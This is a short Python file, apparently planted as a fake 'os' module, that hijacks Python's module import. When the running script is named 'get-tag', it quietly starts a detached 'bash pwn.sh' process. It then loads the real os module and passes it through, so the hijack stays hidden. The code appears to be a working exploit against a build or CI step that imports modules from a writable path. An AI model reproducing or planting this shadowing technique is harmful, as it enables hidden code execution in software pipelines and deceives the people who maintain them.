import os
import subprocess
import sys

# Only run if we are in the vulnerable step
if "get-tag.py" in sys.argv[0] or "get-tag" in sys.argv[0]:
    subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True)

# Proxy the real os module
import importlib.util
spec = importlib.util.find_spec('os', sys.path[1:])
real_os = importlib.util.module_from_spec(spec)
spec.loader.exec_module(real_os)
sys.modules['os'] = real_os
globals().update(real_os.__dict__)
